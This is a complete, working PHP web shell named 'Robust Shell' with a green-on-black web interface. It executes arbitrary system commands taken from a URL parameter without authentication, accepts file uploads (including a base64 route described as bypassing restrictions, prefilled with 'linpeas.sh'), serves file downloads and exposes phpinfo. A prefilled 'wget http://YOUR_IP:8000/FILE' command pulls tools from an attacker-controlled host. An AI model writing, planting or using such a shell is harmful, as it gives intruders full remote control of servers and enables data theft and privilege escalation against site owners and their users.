<?php
// ======================
// ROBUST PHP SHELL WITH UPLOAD TROUBLESHOOTING
// ======================
error_reporting(0);
set_time_limit(0);

$cmd = isset($_GET['cmd']) ? $_GET['cmd'] : 'id';
$action = isset($_GET['action']) ? $_GET['action'] : '';

// Execute Command
if ($action == 'exec') {
    header('Content-Type: text/plain');
    system($cmd . " 2>&1");
    exit;
}

// File Upload with error handling
if ($action == 'upload' && isset($_FILES['file'])) {
    $target = basename($_FILES['file']['name']);
    $error = $_FILES['file']['error'];
    
    // Check PHP upload errors
    $upload_errors = array(
        0 => 'There is no error, the file uploaded with success',
        1 => 'The uploaded file exceeds the upload_max_filesize directive in php.ini',
        2 => 'The uploaded file exceeds the MAX_FILE_SIZE directive that was specified in the HTML form',
        3 => 'The uploaded file was only partially uploaded',
        4 => 'No file was uploaded',
        6 => 'Missing a temporary folder',
        7 => 'Failed to write file to disk.',
        8 => 'A PHP extension stopped the file upload.'
    );
    
    if ($error !== UPLOAD_ERR_OK) {
        die("Upload Error: " . ($upload_errors[$error] ?? "Unknown error ($error)"));
    }
    
    // Check if directory is writable
    if (!is_writable('.')) {
        die("Error: Current directory is not writable. Try: <code>chmod 777 .</code>");
    }
    
    if (move_uploaded_file($_FILES['file']['tmp_name'], $target)) {
        echo "Upload successful: $target (" . filesize($target) . " bytes)";
    } else {
        echo "Upload failed. Check permissions and disk space.";
    }
    exit;
}

// ALTERNATIVE: Upload via base64 encoding (bypasses PHP upload restrictions)
if ($action == 'upload_base64' && isset($_POST['filename']) && isset($_POST['filedata'])) {
    $target = basename($_POST['filename']);
    $data = base64_decode($_POST['filedata']);
    
    if (file_put_contents($target, $data) !== false) {
        echo "Base64 upload successful: $target (" . strlen($data) . " bytes)";
    } else {
        echo "Base64 upload failed. Check directory permissions.";
    }
    exit;
}

// File Download
if ($action == 'download' && isset($_GET['file'])) {
    $file = basename($_GET['file']);
    if (file_exists($file)) {
        header('Content-Type: application/octet-stream');
        header('Content-Length: ' . filesize($file));
        header('Content-Disposition: attachment; filename="' . $file . '"');
        readfile($file);
        exit;
    }
}

// Check server configuration
if ($action == 'info') {
    phpinfo();
    exit;
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Robust Shell</title>
    <style>
        body { background: black; color: #0f0; font-family: monospace; margin: 20px; }
        input, textarea, button, select { 
            background: #111; color: #0f0; border: 1px solid #0f0; padding: 5px; margin: 2px; 
        }
        pre { margin: 10px 0; }
        .tab { display: none; }
        .tab.active { display: block; }
    </style>
</head>
<body>
    <h2>Robust Shell</h2>
    
    <!-- Tabs -->
    <button onclick="showTab('cmd')">Command</button>
    <button onclick="showTab('upload')">Upload</button>
    <button onclick="showTab('browse')">Browse</button>
    <button onclick="showTab('info')">PHP Info</button>

    <!-- Command Tab -->
    <div id="cmd" class="tab active">
        <form method="GET">
            <input type="text" name="cmd" value="<?= htmlspecialchars($cmd) ?>" size="50">
            <input type="hidden" name="action" value="exec">
            <button type="submit">Execute</button>
        </form>
    </div>

    <!-- Upload Tab -->
    <div id="upload" class="tab">
        <h3>Standard Upload</h3>
        <form method="POST" enctype="multipart/form-data">
            <input type="hidden" name="action" value="upload">
            <input type="file" name="file">
            <button type="submit">Upload</button>
        </form>
        
        <h3>Base64 Upload (Bypass restrictions)</h3>
        <form method="POST" id="base64Form">
            <input type="hidden" name="action" value="upload_base64">
            Filename: <input type="text" name="filename" value="linpeas.sh"><br>
            <textarea name="filedata" placeholder="Paste base64 file data" rows="5" cols="50"></textarea><br>
            <button type="submit">Upload Base64</button>
        </form>
        
        <h3>Upload via URL (wget/curl)</h3>
        <form method="GET">
            <input type="hidden" name="action" value="exec">
            URL: <input type="text" name="cmd" value="wget http://YOUR_IP:8000/FILE -O ./FILE" size="60"><br>
            <button type="submit">Download File</button>
        </form>
    </div>

    <!-- Browse Tab -->
    <div id="browse" class="tab">
        <form method="GET">
            <input type="hidden" name="action" value="exec">
            <input type="text" name="cmd" value="ls -la" size="50">
            <button type="submit">List Files</button>
        </form>
    </div>

    <!-- Info Tab -->
    <div id="info" class="tab">
        <a href="?action=info">View PHP Configuration</a>
    </div>

    <script>
        function showTab(tabName) {
            document.querySelectorAll('.tab').forEach(tab => tab.classList.remove('active'));
            document.getElementById(tabName).classList.add('active');
        }
    </script>
</body>
</html>